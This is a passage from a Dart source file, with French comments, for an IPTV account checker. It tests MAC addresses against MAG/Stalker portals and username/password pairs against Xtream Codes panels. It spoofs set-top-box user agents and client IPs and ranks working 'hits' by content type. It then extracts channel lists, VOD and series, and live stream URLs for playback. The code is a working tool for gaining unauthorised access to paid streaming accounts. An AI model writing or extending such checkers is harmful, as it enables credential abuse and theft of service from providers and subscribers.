            realUrl = fu.hasPort ? '${fu.scheme}://${fu.host}:${fu.port}' : '${fu.scheme}://${fu.host}';
          }
        } catch (_) {}
      }

      String m3uVal = 'No M3U';
      if (userVal != null && passVal != null) {
        final base = realUrl.isNotEmpty ? realUrl : portalBase;
        m3uVal = '$base/get.php?username=$userVal&password=$passVal&type=m3u';
      }

      return {
        'valid': true, 'type': 'mag', 'mac': macDecode, 'host': hostEndpoint,
        'exp': expires, 'live': liveCount, 'vod': vodCount, 'series': seriesCount,
        'live_cats': liveCats, 'vod_cats': vodCats, 'series_cats': seriesCats,
        'device_ids': ids, 'responseCode': '200', 'method_used': successMethod,
        'model_used': successModel, 'flux_status': fluxStatus, 'user': userVal, 'pass': passVal, 'm3u': m3uVal,
      };
    } catch (e) {
      return {'valid': false, 'reason': 'Erreur', 'responseCode': 'ERROR'};
    }
  }

  /// Appelle _getWithCurl plusieurs fois jusqu'a obtenir un corps non vide
  /// (le portail peut throttler ponctuellement l'IP directe du telephone).
  Future<String?> _curlRetry(String url, Map<String, String> headers, {int tries = 3}) async {
    for (var i = 0; i < tries; i++) {
      try {
        final (body, st) = await _getWithCurl(url, headers, proxy: null);
        if (st == 200 && body != null && body.trim().isNotEmpty) return body;
      } catch (_) {}
      await Future.delayed(const Duration(milliseconds: 400));
    }
    return null;
  }

  /// Teste la LECTURE reelle d'un flux pour une MAG, EN DIRECT (sans proxy).
  /// Regenere un lien de flux et verifie qu'on recoit vraiment de la video.
  /// Retourne { ok, streamUrl, contentType, node, channel, bytes, reason }.
  /// Le direct est force car les noeuds video bloquent les IP datacenter/proxy.
  Future<Map<String, dynamic>> testMagStream(String server, String mac) async {
    final macDecode = Uri.decodeComponent(mac).toUpperCase().replaceAll('-', ':');
    if (!_isValidStalkerMac(macDecode)) {
      return {'ok': false, 'reason': 'MAC invalide'};
    }
    final ids = _generateIds(macDecode);
    final portal = _normalizeMagPortal(server);
    final serv = portal['serv']!;
    final endpoints = _magEndpointCandidates(server);
    final ip = _randomFrenchIp();
    const ua = 'Mozilla/5.0 (QtEmbedded; U; Linux; C) AppleWebKit/533.3 '
        '(KHTML, like Gecko) MAG250 stbapp ver: 4 rev: 1612 Mobile Safari/533.3';

    // 1) Handshake DIRECT (proxy: null) -> token + bon endpoint
    String? token;
    String host = endpoints.first;
    for (final ep in endpoints) {
      final hsUrl = '$ep?type=stb&action=handshake&token=&prehash=0&JsHttpRequest=1-xml';
      final (body, st) = await _getWithCurl(
          hsUrl, _getMagHeaders(ep, serv, ua, macDecode, ids['adid']!, ip, ''),
          proxy: null);
      if (st == 404) continue;
      if (st == 200 && body != null) {
        final m = RegExp(r'"token"\s*:\s*"([^"]+)"').firstMatch(body);
        if (m != null) { token = m.group(1); host = ep; break; }
      }
    }
    if (token == null || token.isEmpty) {
      return {'ok': false, 'reason': 'Pas de token en direct (ton IP est peut-etre bloquee pour le handshake).'};
    }
    final headers = _getMagHeaders(host, serv, ua, macDecode, ids['adid']!, ip, token);

    // 2) Genres -> premier genre (avec ré-essais)
    String genreId = '';
    final g = await _curlRetry('$host?type=itv&action=get_genres&JsHttpRequest=1-xml', headers);
    if (g != null) {
      try {
        final list = _parseGenreList(jsonDecode(g))
            .where((x) => x is Map && x['id'].toString() != '*' && x['id'].toString().isNotEmpty)
            .toList();
        if (list.isNotEmpty) genreId = list.first['id'].toString();
      } catch (_) {}
    }

    // 3) Liste des chaines -> commande (cmd) + nom. On essaie get_ordered_list
    //    (avec le genre, puis sans), puis get_all_channels en dernier recours.
    String? realCmd;
    String? chName;

    void pickFrom(String? body) {
      if (realCmd != null || body == null) return;
      try {
        final d = jsonDecode(body);
        final js = d is Map ? d['js'] : null;
        final data = js is Map ? js['data'] : (js is List ? js : null);
        if (data is List && data.isNotEmpty) {
          for (final c in data) {
            final cmd = (c is Map ? c['cmd']?.toString() : null) ?? '';
            if (cmd.isNotEmpty) {
              realCmd = cmd;
              chName = c['name']?.toString();
              break;
            }
          }
        }
      } catch (_) {}
    }

    pickFrom(await _curlRetry('$host?type=itv&action=get_ordered_list&genre=$genreId&force_ch_link_check=&fav=0&sortby=number&hd=0&p=1&JsHttpRequest=1-xml', headers));
    if (realCmd == null) {
      pickFrom(await _curlRetry('$host?type=itv&action=get_ordered_list&genre=*&p=1&JsHttpRequest=1-xml', headers));
    }
    if (realCmd == null) {
      pickFrom(await _curlRetry('$host?type=itv&action=get_all_channels&JsHttpRequest=1-xml', headers));
    }
    if (realCmd == null || realCmd!.isEmpty) {
      return {'ok': false, 'reason': 'Aucune chaine recuperee (ton IP est peut-etre throttlee, reessaie).'};
    }

    // 4) create_link -> URL de flux reelle
    String streamUrl = '';
    final cmdEnc = Uri.encodeComponent(realCmd!);
    final lk = await _curlRetry('$host?type=itv&action=create_link&cmd=$cmdEnc&JsHttpRequest=1-xml', headers);
    if (lk != null) {
      try {
        final lkData = jsonDecode(lk);
        final js = lkData is Map ? lkData['js'] : null;
        final cmd = js is Map ? (js['cmd']?.toString() ?? '') : '';
        streamUrl = cmd.replaceAll('ffmpeg ', '').replaceAll('ffmpeg', '').trim();
      } catch (_) {}
    }
    if (streamUrl.isEmpty || !streamUrl.startsWith('http')) {
      final direct = realCmd!.replaceAll('ffmpeg ', '').replaceAll('ffmpeg', '').trim();
      if (direct.startsWith('http')) streamUrl = direct;
    }
    if (streamUrl.isEmpty) {
      return {'ok': false, 'reason': 'Lien de flux non genere'};
    }

    // 5) Verifie que la video arrive VRAIMENT (direct, suit les redirections).
    //    On tente l'URL telle quelle, puis un repli http:80 si elle est en
    //    https:443 (le flux reel de ces portails est souvent servi en http:80).
    final candidates = <String>[streamUrl];
    try {
      final u = Uri.parse(streamUrl);
      if (u.scheme == 'https') {
        candidates.add(u.replace(scheme: 'http', port: 80).toString());
      }
    } catch (_) {}

    // En-tetes que la box/TV MAG envoie au noeud video : sans eux, beaucoup
    // de noeuds repondent une page d'erreur HTML au lieu de la video.
    final streamHeaders = {
      'User-Agent': ua,
      'Referer': serv,
      'Accept': '*/*',
      'Cookie': 'mac=$macDecode; stb_lang=en; timezone=Europe/Paris',
      'Authorization': 'Bearer $token',
    };

    Map<String, dynamic>? lastErr;
    for (final url in candidates) {
      try {
        final dio = Dio(BaseOptions(
          followRedirects: true,
          maxRedirects: 5,
          responseType: ResponseType.stream,
          validateStatus: (s) => s != null && s < 400,
          connectTimeout: const Duration(seconds: 12),
          receiveTimeout: const Duration(seconds: 15),
          headers: streamHeaders,
        ));
        final resp = await dio.get(url);
        final ct = (resp.headers.value('content-type') ?? '').toLowerCase();
        final node = resp.realUri.host;

        int got = 0;
        final body = resp.data as ResponseBody;
        await for (final chunk in body.stream) {
          got += chunk.length;
          if (got > 8192) break;
        }

        // Un vrai flux = n'importe quels octets d'un noeud qui ne renvoie PAS
        // une page d'erreur HTML/JSON. Le mini lecteur reste le juge final.
        final isErrorPage = ct.contains('text/html') || ct.contains('application/json');
        final looksVideo = !isErrorPage && (got > 0 ||
            ct.contains('video') || ct.contains('mp2t') ||
            ct.contains('octet-stream') || ct.contains('mpegurl') ||
            ct.contains('mpeg'));
        if (looksVideo) {
          return {
            'ok': true,
            'streamUrl': url,
            'contentType': ct.isEmpty ? 'video/mp2t' : ct,
            'node': node,
            'channel': chName,
            'bytes': got,
          };
        }
        lastErr = {
          'ok': false,
          'reason': isErrorPage
              ? 'Le noeud video renvoie une page d\'erreur (compte peut-etre sature/limite).'
              : 'Le serveur video repond mais 0 octet. Lance quand meme le mini lecteur, il gere mieux les flux TS/HLS.',
          'streamUrl': url,
          'node': node,
        };
      } catch (e) {
        lastErr = {'ok': false, 'reason': 'Flux injoignable en direct : $e', 'streamUrl': url};
      }
    }
    return lastErr ?? {'ok': false, 'reason': 'Flux injoignable', 'streamUrl': streamUrl};
  }

  static const String _magUa =
      'Mozilla/5.0 (QtEmbedded; U; Linux; C) AppleWebKit/533.3 '
      '(KHTML, like Gecko) MAG250 stbapp ver: 4 rev: 1612 Mobile Safari/533.3';

  /// Recupere la LISTE des chaines live d'un portail MAG (pour zapper dans le
  /// mini lecteur). Retourne {ok, host, serv, token, mac, channels:[{name,cmd}]}.
  Future<Map<String, dynamic>> getMagChannelList(String server, String mac) async {
    final macDecode = Uri.decodeComponent(mac).toUpperCase().replaceAll('-', ':');
    if (!_isValidStalkerMac(macDecode)) {
      return {'ok': false, 'reason': 'MAC invalide'};
    }
    final ids = _generateIds(macDecode);
    final portal = _normalizeMagPortal(server);
    final serv = portal['serv']!;
    final endpoints = _magEndpointCandidates(server);
    final ip = _randomFrenchIp();

    String? token;
    String host = endpoints.first;
    for (final ep in endpoints) {
      final hsUrl = '$ep?type=stb&action=handshake&token=&prehash=0&JsHttpRequest=1-xml';
      final (body, st) = await _getWithCurl(
          hsUrl, _getMagHeaders(ep, serv, _magUa, macDecode, ids['adid']!, ip, ''),
          proxy: null);
      if (st == 404) continue;
      if (st == 200 && body != null) {
        final m = RegExp(r'"token"\s*:\s*"([^"]+)"').firstMatch(body);
        if (m != null) { token = m.group(1); host = ep; break; }
      }
    }
    if (token == null || token.isEmpty) {
      return {'ok': false, 'reason': 'Pas de token en direct (IP peut-etre bloquee).'};
    }
    final headers = _getMagHeaders(host, serv, _magUa, macDecode, ids['adid']!, ip, token);

    // 1) Table des genres/categories : id -> titre (dans l'ordre du portail).
    final genreTitle = <String, String>{};
    final genreOrder = <String>[]; // titres dans l'ordre
    final genreIds = <String>[];   // ids (hors "*")
    final gBody = await _curlRetry('$host?type=itv&action=get_genres&JsHttpRequest=1-xml', headers);
    if (gBody != null) {
      try {
        for (final x in _parseGenreList(jsonDecode(gBody))) {
          if (x is! Map) continue;
          final gid = x['id']?.toString() ?? '';
          final title = (x['title']?.toString() ?? '').trim();
          if (gid.isEmpty || gid == '*') continue;
          genreTitle[gid] = title.isEmpty ? 'Categorie $gid' : title;
          genreOrder.add(genreTitle[gid]!);
          genreIds.add(gid);
        }
      } catch (_) {}
    }

    final channels = <Map<String, String>>[];
    void collect(String? body) {
      if (body == null) return;
      try {
        final d = jsonDecode(body);
        final js = d is Map ? d['js'] : null;
        final data = js is Map ? js['data'] : (js is List ? js : null);
        if (data is List) {
          for (final c in data) {
            if (c is! Map) continue;
            final cmd = c['cmd']?.toString() ?? '';
            final name = c['name']?.toString() ?? '';
            if (cmd.isEmpty) continue;
            final gid = c['tv_genre_id']?.toString() ?? '';
            final cat = genreTitle[gid] ?? 'Autres';
            channels.add({
              'name': name.isEmpty ? 'Chaine' : name,
              'cmd': cmd,
              'category': cat,
              'type': 'itv',
            });
          }
        }
      } catch (_) {}
    }

    // get_all_channels d'abord (liste complete avec tv_genre_id).
    collect(await _curlRetry('$host?type=itv&action=get_all_channels&JsHttpRequest=1-xml', headers));
    // Repli : parcourir les genres un par un (la categorie est alors connue).
    if (channels.isEmpty) {
      for (final gid in genreIds.take(12)) {
        final before = channels.length;
        collect(await _curlRetry('$host?type=itv&action=get_ordered_list&genre=$gid&force_ch_link_check=&fav=0&sortby=number&hd=0&p=1&JsHttpRequest=1-xml', headers));
        // Les chaines de ce genre n'ont pas tv_genre_id : on force la categorie.
        for (int i = before; i < channels.length; i++) {
          if (channels[i]['category'] == 'Autres') {
            channels[i]['category'] = genreTitle[gid] ?? 'Autres';
          }
        }
        if (channels.length > 600) break;
      }
    }
    if (channels.isEmpty) {
      return {'ok': false, 'reason': 'Aucune chaine recuperee (IP peut-etre throttlee, reessaie).'};
    }

    // Liste ordonnee des categories reellement presentes.
    final present = <String>{for (final c in channels) c['category'] ?? 'Autres'};
    final categories = <String>[
      for (final t in genreOrder) if (present.contains(t)) t,
      if (present.contains('Autres')) 'Autres',
    ];

    return {
      'ok': true,
      'host': host,
      'serv': serv,
      'token': token,
      'mac': macDecode,
      'channels': channels,
      'categories': categories,
    };
  }

  /// Recupere les categories + items d'un type de contenu (vod=films,
  /// series=series) en REUTILISANT la session (token) deja obtenue pour le
  /// live -> pas de nouveau handshake, donc pas de coupure de session.
  /// Retourne {ok, channels:[{name,cmd,category,type}], categories:[...]}.
  Future<Map<String, dynamic>> getMagCategoryList({
    required String host,
    required String serv,
    required String mac,
    required String token,
    required String type, // 'vod' ou 'series'
  }) async {
    final ids = _generateIds(mac);
    final ip = _randomFrenchIp();
    final headers = _getMagHeaders(host, serv, _magUa, mac, ids['adid']!, ip, token);

    final catTitle = <String, String>{};
    final catOrder = <String>[];
    final catIds = <String>[];
    final cBody = await _curlRetry('$host?type=$type&action=get_categories&JsHttpRequest=1-xml', headers);
    if (cBody != null) {
      try {
        final js = (jsonDecode(cBody) is Map) ? jsonDecode(cBody)['js'] : null;
        if (js is List) {
          for (final x in js) {
            if (x is! Map) continue;
            final id = x['id']?.toString() ?? '';
            final title = (x['title']?.toString() ?? '').trim();
            if (id.isEmpty || id == '*') continue;
            catTitle[id] = title.isEmpty ? 'Categorie $id' : title;
            catOrder.add(catTitle[id]!);
            catIds.add(id);
          }
        }
      } catch (_) {}
    }
    if (catIds.isEmpty) {
      return {'ok': false, 'reason': 'Aucune categorie $type'};
    }

    final items = <Map<String, String>>[];
    for (final cid in catIds) {
      final body = await _curlRetry('$host?type=$type&action=get_ordered_list&category=$cid&sortby=added&p=1&JsHttpRequest=1-xml', headers);
      if (body == null) continue;
      try {
        final d = jsonDecode(body);
        final js = d is Map ? d['js'] : null;
        final data = js is Map ? js['data'] : (js is List ? js : null);
        if (data is List) {
          for (final c in data) {
            if (c is! Map) continue;
            final cmd = c['cmd']?.toString() ?? '';
            final name = c['name']?.toString() ?? '';
            final id = c['id']?.toString() ?? '';
            if (type == 'series') {
              // Une serie = un dossier d'episodes : on la garde (meme sans cmd)
              // avec son id pour pouvoir charger les episodes au clic.
              if (id.isEmpty && cmd.isEmpty) continue;
              items.add({
                'name': name.isEmpty ? 'Serie' : name,
                'cmd': cmd,
                'category': catTitle[cid] ?? 'Autres',
                'type': 'series',
                'seriesId': id,
                'catId': cid,
              });
            } else {
              if (cmd.isEmpty) continue;
              items.add({
                'name': name.isEmpty ? 'Titre' : name,
                'cmd': cmd,
                'category': catTitle[cid] ?? 'Autres',
                'type': type,
              });
            }
          }
        }
      } catch (_) {}
      if (items.length > 800) break;
    }
    if (items.isEmpty) {
      return {'ok': false, 'reason': 'Aucun contenu $type recupere'};
    }
    final present = <String>{for (final c in items) c['category'] ?? 'Autres'};
    final categories = <String>[for (final t in catOrder) if (present.contains(t)) t];
    return {'ok': true, 'channels': items, 'categories': categories};
  }

  /// Recupere les episodes d'une serie (type=series) en reutilisant la session.
  /// Retourne {ok, episodes:[{name, cmd, episode}]}.
  Future<Map<String, dynamic>> getMagSeriesEpisodes({
    required String host,
    required String serv,
    required String mac,
    required String token,
    required String seriesId,
    String catId = '',
  }) async {
    final ids = _generateIds(mac);
    final ip = _randomFrenchIp();
    final headers = _getMagHeaders(host, serv, _magUa, mac, ids['adid']!, ip, token);
    final episodes = <Map<String, String>>[];
    // On parcourt quelques pages (saisons/episodes selon le portail).
    for (int page = 1; page <= 3; page++) {
      final body = await _curlRetry(
          '$host?type=series&action=get_ordered_list&movie_id=$seriesId&category=$catId&season_id=0&episode_id=0&p=$page&JsHttpRequest=1-xml',
          headers);
      if (body == null) break;
      int added = 0;
      try {
        final d = jsonDecode(body);
        final js = d is Map ? d['js'] : null;
        final data = js is Map ? js['data'] : (js is List ? js : null);
        if (data is List) {
          for (final c in data) {
            if (c is! Map) continue;
            final cmd = c['cmd']?.toString() ?? '';
            final name = c['name']?.toString() ?? '';
            final serie = c['series'];
            if (serie is List && serie.isNotEmpty) {
              // La chaine porte une liste de numeros d'episodes.
              for (final ep in serie) {
                episodes.add({
                  'name': '${name.isEmpty ? 'Episode' : name} - Ep $ep',
                  'cmd': cmd,
                  'episode': ep.toString(),
                });
                added++;
              }
            } else if (cmd.isNotEmpty) {
              episodes.add({'name': name.isEmpty ? 'Episode' : name, 'cmd': cmd, 'episode': ''});
              added++;
            }
          }
        }
      } catch (_) {}
      if (added == 0) break;
      if (episodes.length > 300) break;
    }
    return {'ok': episodes.isNotEmpty, 'episodes': episodes};
  }

  /// Genere l'URL de flux reelle d'un item choisi (create_link), avec le token
  /// de session deja obtenu. [type] = itv (live), vod (film) ou series.
  /// [episode] = numero d'episode (series uniquement).
  Future<String?> createMagStreamUrl({
    required String host,
    required String serv,
    required String mac,
    required String token,
    required String cmd,
    String type = 'itv',
    String episode = '',
  }) async {
    final ids = _generateIds(mac);
    final ip = _randomFrenchIp();
    final headers = _getMagHeaders(host, serv, _magUa, mac, ids['adid']!, ip, token);
    final cmdEnc = Uri.encodeComponent(cmd);
    final epParam = (type == 'series' && episode.isNotEmpty) ? '&series=$episode' : '';
    final lk = await _curlRetry('$host?type=$type&action=create_link&cmd=$cmdEnc$epParam&JsHttpRequest=1-xml', headers);
    String streamUrl = '';
    if (lk != null) {
      try {
        final js = (jsonDecode(lk) is Map) ? jsonDecode(lk)['js'] : null;
        final c = js is Map ? (js['cmd']?.toString() ?? '') : '';
        streamUrl = c.replaceAll('ffmpeg ', '').replaceAll('ffmpeg', '').trim();
      } catch (_) {}
    }
    if (streamUrl.isEmpty || !streamUrl.startsWith('http')) {
      final direct = cmd.replaceAll('ffmpeg ', '').replaceAll('ffmpeg', '').trim();
      if (direct.startsWith('http')) streamUrl = direct;
    }
    return streamUrl.startsWith('http') ? streamUrl : null;
  }

  (String, String) _parseXtreamExpiry(dynamic expVal) {
    final raw = (expVal ?? '').toString().trim();
    if (raw.isEmpty || _nullDates.contains(raw)) return ('Unlimited', '9999');
    final ts = int.tryParse(raw);
    if (ts != null && ts > 1000000000) {
      final dt = DateTime.fromMillisecondsSinceEpoch(ts * 1000);
      final days = dt.difference(DateTime.now()).inDays;
      return ('${dt.day}/${dt.month}/${dt.year}', '$days');
    }
    final dt = _parseExpiryDate(raw);
    if (dt != null) {
      final days = dt.difference(DateTime.now()).inDays;
      return ('${dt.day}/${dt.month}/${dt.year}', '$days');
    }
    return (raw, '?');
  }

  Future<Response?> _tryXtreamEndpoints(Dio dio, String base, String user, String pass, Map<String, String> headers, int timeoutSec) async {
    final u = Uri.encodeComponent(user);
    final p = Uri.encodeComponent(pass);
    for (final ep in ['$base/player_api.php?username=$u&password=$p', '$base/panel_api.php?username=$u&password=$p', '$base/api/player_api.php?username=$u&password=$p']) {
      final r = await _getWithRetry(dio, ep, headers, baseTimeout: timeoutSec);
      if (r != null && r.statusCode == 200) {
        final text = r.data.toString().trim();
        if (text.startsWith('{') || text.startsWith('[')) {
          try {
            final data = r.data is Map ? r.data : jsonDecode(r.data);
            if (data is Map && (data.containsKey('user_info') || data.containsKey('server_info'))) {
              return r;
            }
          } catch (_) {}
        }
      }
    }
    return null;
  }

  Future<Map<String, dynamic>> _checkXtream(String server, String user, String pass, Map<String, String>? proxy) async {
    final dio = _getDio(proxy);
    var base = server.trimRight().replaceAll(RegExp(r'/+$'), '');
    if (base.endsWith('/c')) {
      base = base.substring(0, base.length - 2);
    }
    if (!base.startsWith('http')) base = 'http://$base';

    final ua = _randomUa(_xtreamUserAgents);
    final headers = {'User-Agent': ua, 'Accept': '*/*', 'Connection': 'keep-alive'};

    final resp = await _tryXtreamEndpoints(dio, base, user, pass, headers, 12);
    if (resp == null) {
      return {'valid': false, 'responseCode': 'FAIL'};
    }

    dynamic data;
    try {
      data = resp.data is Map ? resp.data : jsonDecode(resp.data);
    } catch (_) {
      return {'valid': false, 'reason': 'Reponse non-JSON', 'responseCode': 'FAIL'};
    }

    if (data is! Map) {
      return {'valid': false, 'reason': 'user_info vide', 'responseCode': 'FAIL'};
    }
    var ui = data['user_info'];
    if (ui == null) {
      if (data.containsKey('auth') || data.containsKey('username') || data.containsKey('status')) {
        ui = data;
      } else {
        return {'valid': false, 'reason': 'user_info vide', 'responseCode': 'FAIL'};
      }
    }

    if ('${ui['auth']}' == '0' || ui['status'] == 'Disabled' || ui['status'] == 'Banned' || '${ui['status']}'.toLowerCase() == 'banned' || '${ui['status']}'.toLowerCase() == 'disabled') {
      return {'valid': false, 'reason': 'Compte banni/désactivé', 'responseCode': 'FAIL'};
    }

    final (expires, days) = _parseXtreamExpiry(ui['exp_date']);
    if (days != '9999' && days != '?') {
      final d = int.tryParse(days);
      if (d != null && d < 0) {
        return {'valid': false, 'reason': 'expire', 'responseCode': 'FAIL'};
      }
    }

    int live = 0, vod = 0, series = 0;
    List<String> liveNames = [], vodNames = [], seriesNames = [];

    final endpoints = [
      {'act': 'get_live_categories', 'key': 'live'},
      {'act': 'get_vod_categories', 'key': 'vod'},
      {'act': 'get_series_categories', 'key': 'series'},
    ];

    for (final ep in endpoints) {
      final u = Uri.encodeComponent(user);
      final p = Uri.encodeComponent(pass);
      for (final url in [
        '$base/player_api.php?username=$u&password=$p&action=${ep['act']}',
        '$base/panel_api.php?username=$u&password=$p&action=${ep['act']}',
      ]) {
        try {
          final respCat = await dio.get(url, options: Options(headers: headers));
          if (respCat.statusCode == 200) {
            final cats = respCat.data is List ? respCat.data : jsonDecode(respCat.data);
            if (cats is List && cats.isNotEmpty) {
              final names = cats.where((c) => c is Map && c['category_name'] != null).map((c) => c['category_name'].toString()).toList();
              if (ep['key'] == 'live') { live = cats.length; liveNames = names; }
              if (ep['key'] == 'vod') { vod = cats.length; vodNames = names; }
              if (ep['key'] == 'series') { series = cats.length; seriesNames = names; }
              break;
            }
          }
        } catch (_) {
          continue;
        }
      }
    }

    String hitType = 'EMPTY';
    if ('${ui['is_trial']}' == '1') {
      hitType = 'TRIAL';
    } else if (live > 0 && vod > 0 && series > 0) {
      hitType = 'FULL';
    } else if (live > 0) {
      hitType = 'LIVE';
    } else if (vod > 0) {
      hitType = 'VOD';
    } else if (series > 0) {
      hitType = 'SERIES';
    }

    if (hitType == 'EMPTY') {
      return {'valid': false, 'reason': 'Compte vide', 'responseCode': 'FAIL'};
    }

    return {
      'valid': true, 'type': 'xtream', 'user': user, 'pass': pass, 'host': base,
      'exp': expires, 'days': days, 'live': live, 'vod': vod, 'series': series,
      'live_cats': liveNames, 'vod_cats': vodNames, 'series_cats': seriesNames,
      'hit_type': hitType, 'max_conn': ui['max_connections'] ?? '1', 'responseCode': '200',
      'm3u': '$base/get.php?username=$user&password=$pass&type=m3u_plus',
    };
  }

  Future<Map<String, dynamic>> _checkM3U(String server, String user, String pass, Map<String, String>? proxy) async {
    final dio = _getDio(proxy);
    var base = server.trimRight().replaceAll(RegExp(r'/+$'), '');
    if (base.endsWith('/c')) {
      base = base.substring(0, base.length - 2);
    }
    if (!base.startsWith('http')) base = 'http://$base';

    final url = '$base/get.php?username=${Uri.encodeComponent(user)}&password=${Uri.encodeComponent(pass)}&type=m3u_plus';
    final headers = {'User-Agent': _randomUa(_xtreamUserAgents)};

    final response = await _getWithRetry(dio, url, headers, baseTimeout: 10);
    if (response == null) {
      return {'valid': false, 'responseCode': 'Timeout'};
    }
    if (response.statusCode == 200 && response.data.toString().contains('#EXTM3U')) {
      return {'valid': true, 'type': 'm3u', 'user': user, 'pass': pass, 'host': base, 'exp': 'N/A', 'live': 0, 'vod': 0, 'series': 0, 'responseCode': '200'};
    }
    return {'valid': false, 'responseCode': '${response.statusCode}'};
  }
}